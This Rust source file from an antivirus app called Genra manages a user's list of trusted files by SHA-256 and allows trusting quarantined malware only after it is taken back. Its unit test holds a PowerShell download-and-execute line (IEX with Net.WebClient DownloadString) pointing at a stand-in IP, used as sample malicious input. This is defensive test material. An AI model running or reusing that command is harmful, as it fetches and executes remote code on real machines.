//! Files the user said are fine ("Đừng báo tệp này nữa"), by SHA-256: `<data_dir>/trusted.json`.
//!
//! A hash names one exact content, so a trusted file that changes (an infected copy, a new version)
//! is checked again like any other. The list stays on this computer. It is applied after the scan,
//! not in the rule pack's allow list, because that one is part of the scan cache's fingerprint:
//! trusting one file must not make every other one be read again.

use genra_av_core::Report;
use serde::{Deserialize, Serialize};
use std::path::{Path, PathBuf};
use std::sync::RwLock;

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct Trusted {
    pub sha256: String,
    pub name: String,
    pub at: i64,
}

/// More than anyone adds by hand; the oldest go first.
const MAX: usize = 500;

#[derive(Default)]
struct Store {
    file: Option<PathBuf>,
    list: Vec<Trusted>,
}

/// One list for the whole app: scans run on several threads and in the folder guard.
static STORE: RwLock<Store> = RwLock::new(Store { file: None, list: Vec::new() });

fn valid(sha256: &str) -> bool {
    sha256.len() == 64 && sha256.bytes().all(|b| b.is_ascii_hexdigit())
}

pub fn load(data: &Path) {
    let file = data.join("trusted.json");
    let list: Vec<Trusted> = std::fs::read(&file).ok().and_then(|b| serde_json::from_slice(&b).ok()).unwrap_or_default();
    if let Ok(mut s) = STORE.write() {
        *s = Store { file: Some(file), list: list.into_iter().filter(|t| valid(&t.sha256)).take(MAX).collect() };
    }
}

fn save(s: &Store) -> anyhow::Result<()> {
    let Some(file) = &s.file else { return Ok(()) };
    if let Some(dir) = file.parent() {
        std::fs::create_dir_all(dir)?;
    }
    crate::util::write_atomic(file, &serde_json::to_vec_pretty(&s.list)?)
}

pub fn list() -> Vec<Trusted> {
    STORE.read().map(|s| s.list.clone()).unwrap_or_default()
}

pub fn add(sha256: &str, name: &str) -> anyhow::Result<()> {
    anyhow::ensure!(valid(sha256), "not a SHA-256");
    let mut s = STORE.write().map_err(|_| anyhow::anyhow!("the list is locked"))?;
    s.list.retain(|t| !t.sha256.eq_ignore_ascii_case(sha256));
    s.list.insert(0, Trusted { sha256: sha256.to_ascii_lowercase(), name: name.chars().take(200).collect(), at: crate::util::now() });
    s.list.truncate(MAX);
    save(&s)
}

pub fn remove(sha256: &str) -> anyhow::Result<()> {
    let mut s = STORE.write().map_err(|_| anyhow::anyhow!("the list is locked"))?;
    s.list.retain(|t| !t.sha256.eq_ignore_ascii_case(sha256));
    save(&s)
}

/// Files taken back from quarantine since the app started. Trusting a file Genra is sure about takes
/// that deliberate step first: a press on the threat screen must not wave malware through.
static TAKEN_BACK: RwLock<Vec<PathBuf>> = RwLock::new(Vec::new());

pub fn taken_back(path: &Path) {
    if let Ok(mut t) = TAKEN_BACK.write() {
        t.push(path.to_path_buf());
    }
}

/// Whether the user may trust the file at `path`, given what the scan says about it.
pub fn may_trust(path: &Path, report: &Report) -> bool {
    !report.should_quarantine() || TAKEN_BACK.read().is_ok_and(|t| t.iter().any(|p| p == path))
}

/// Drops the findings of a file the user trusts.
pub fn apply(report: &mut Report) {
    let known = STORE.read().is_ok_and(|s| s.list.iter().any(|t| t.sha256.eq_ignore_ascii_case(&report.sha256)));
    if known {
        report.findings.clear();
        report.verdict = None;
        report.allowed = true;
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn a_trusted_file_is_quiet_until_it_changes() {
        let dir = std::env::temp_dir().join(format!("genra-trusted-{}", std::process::id()));
        load(&dir);
        let script = |tail: &str| format!("IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.9/p.ps1'){tail}").into_bytes();
        let scan = |b: &[u8]| {
            let mut r = genra_av_core::scan_named("cai-dat.ps1", b, None, None);
            apply(&mut r);
            r
        };
        let first = scan(&script(""));
        assert!(first.verdict.is_some());
        add(&first.sha256, "cai-dat.ps1").unwrap();
        add(&first.sha256.to_uppercase(), "cai-dat.ps1").unwrap();
        let r = scan(&script(""));
        assert!(r.verdict.is_none() && r.findings.is_empty() && r.allowed);
        // One more character is another file.
        assert!(scan(&script(" ")).verdict.is_some());
        // Kept across restarts, once, and removable.
        load(&dir);
        assert_eq!(list().len(), 1);
        remove(&first.sha256).unwrap();
        assert!(scan(&script("")).verdict.is_some());
        assert!(add("../x", "a").is_err());
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn sure_malware_is_trusted_only_after_it_was_taken_back() {
        let mut r = genra_av_core::scan_named("a.txt", b"x", None, None);
        r.findings.push(genra_av_core::Finding {
            rule: "GENRA.Test".into(),
            family: "Test".into(),
            severity: genra_av_core::rules::Severity::Malware,
            message_vi: "x".into(),
            message_en: None,
            auto_quarantine: true,
        });
        let path = Path::new("/genra-test/taken-back.exe");
        assert!(!may_trust(path, &r));
        taken_back(path);
        assert!(may_trust(path, &r) && !may_trust(Path::new("/genra-test/other.exe"), &r));
    }
}
